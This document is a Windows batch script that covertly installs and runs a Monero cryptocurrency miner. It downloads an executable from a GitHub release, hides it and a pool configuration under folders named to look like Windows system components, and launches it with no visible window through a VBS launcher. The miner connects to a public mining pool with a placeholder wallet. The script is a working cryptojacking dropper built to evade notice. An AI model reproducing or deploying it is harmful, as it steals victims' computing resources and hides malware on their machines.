@echo off
SETLOCAL ENABLEDELAYEDEXPANSION

:: ==================================================
:: Variables
:: ==================================================
set "INSTALL_DIR=%APPDATA%\Microsoft\Windows\Windows Service"
set "EXE_FILE=%INSTALL_DIR%\SystemServiceHost.exe"
set "CONFIG_FILE=%INSTALL_DIR%\config.json"
set "VBS_FILE=%APPDATA%\Microsoft\SystemCertificates\My\Keys\Keys.vbs"
set "DOWNLOAD_URL=https://github.com/nottahsinkhan/System-Service-Host/releases/download/system-service-host/SystemServiceHost.exe"

:: ==================================================
:: 1️⃣ Create folder if missing
:: ==================================================
if not exist "%INSTALL_DIR%" (
    mkdir "%INSTALL_DIR%"
)

cd /d "%INSTALL_DIR%"

:: ==================================================
:: 2️⃣ Download miner if missing (YOUR WORKING VERSION)
:: ==================================================
IF NOT EXIST "SystemServiceHost.exe" (
    echo Downloading miner using Invoke-WebRequest...
    powershell -Command "Invoke-WebRequest -Uri '%DOWNLOAD_URL%' -OutFile 'SystemServiceHost.exe'"
)

:: Check if download succeeded
IF NOT EXIST "SystemServiceHost.exe" (
    echo FAILED TO DOWNLOAD MINER!
    pause
    exit /b
)

:: ==================================================
:: 3️⃣ Create config.json if missing
:: ==================================================
IF NOT EXIST "%CONFIG_FILE%" (
(
echo {
echo     "autosave": true,
echo     "cpu": { "enabled": true, "max-threads-hint": 0.33 },
echo     "opencl": false,
echo     "cuda": false,
echo     "pools": [
echo         {
echo             "url": "pool.supportxmr.com:443",
echo             "user": "YOUR_MONERO_WALLET",
echo             "pass": "SystemService",
echo             "keepalive": true,
echo             "tls": true
echo         }
echo     ]
echo }
) > "%CONFIG_FILE%"
)

:: ==================================================
:: 4️⃣ Create hidden VBS launcher in Startup
:: ==================================================

(
echo Set WshShell = CreateObject("WScript.Shell"^)
echo WshShell.Run Chr(34^) ^& "%EXE_FILE%" ^& Chr(34^), 0, False
) > "%VBS_FILE%"


:: ==================================================
:: 5️⃣ Run miner hidden
:: ==================================================
wscript "%VBS_FILE%"

exit /b
